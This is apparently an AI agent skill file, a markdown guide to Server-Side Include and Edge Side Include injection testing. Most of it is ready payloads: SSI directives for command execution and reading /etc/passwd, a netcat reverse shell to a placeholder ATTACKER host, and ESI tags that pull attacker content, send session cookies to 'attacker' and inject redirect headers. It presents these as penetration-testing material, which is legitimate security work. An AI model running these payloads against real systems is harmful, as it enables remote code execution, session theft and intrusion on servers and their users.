---
name: server-side-include-injection
description: "SSI / ESI injection testing. Use when reflected input lands in pages parsed for Server-Side Includes, or passes through a caching surrogate that evaluates Edge Side Includes."
metadata:
  user-invocable: "true"
---

# Server Side Include Injection (SSI / ESI)

## Shortcut
If reflected input is processed by an SSI-enabled server (.shtml, Apache/Nginx SSI), inject `<!--#exec cmd="id" -->` for RCE or `<!--#include file="/etc/passwd" -->` for file read. If a caching surrogate (Varnish/Squid/Fastly/Akamai) is in front, inject ESI tags (`<esi:include src=...>`) for SSRF/XSS/cookie theft.

## Detection
- Inject `<!--#echo var="DATE_LOCAL" -->`; if the response shows the server date, SSI executes.
- ESI: inject `<esi:include src="http://<collab>/">`; a callback confirms ESI processing (surrogate may need `Surrogate-Control: content="ESI/1.0"`).
- False positives: tags reflected literally/escaped = not processed. Require the directive's *effect* (date, callback, file content).

## Payloads
SSI:
```
<!--#echo var="DATE_LOCAL" -->                 # confirm
<!--#printenv -->                              # env/secrets
<!--#include file="/etc/passwd" -->            # file read
<!--#include virtual="/secret" -->
<!--#exec cmd="id" -->                         # RCE
<!--#exec cmd="mkfifo /tmp/f;nc ATTACKER 4444 0</tmp/f|/bin/sh 1>/tmp/f;rm /tmp/f" -->
```
ESI (via caching surrogate):
```
<esi:include src=http://<collab>/>             # SSRF/blind detect
<esi:include src=http://attacker/xss.html>     # XSS
<esi:include src=http://attacker/?c=$(HTTP_COOKIE)>   # cookie theft (Squid/Akamai)
<esi:include src="secret.txt">                 # file include
<!--esi $add_header('Location','http://attacker') -->
```

## Bypasses
- SSI blocked but ESI surrogate present (or vice versa) — test both.
- Surrogate ignores ESI unless upstream signals it -> see if you can inject the `Surrogate-Control` response header (via another bug).

## Escalation & Impact
- SSI `exec` -> RCE on the web server. ESI -> SSRF to internal services, XSS, session-cookie theft, cache poisoning for all users.
- Demonstrate with `id` (SSI) or an internal SSRF read / cookie exfil (ESI).

## Tools
- [SSTImap](https://github.com/vladko312/SSTImap) (`-e SSI` / `--legacy`), Collaborator/interactsh for ESI callbacks.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Include%20Injection
- https://gosecure.ai/blog/2018/04/03/beyond-xss-edge-side-include-injection/
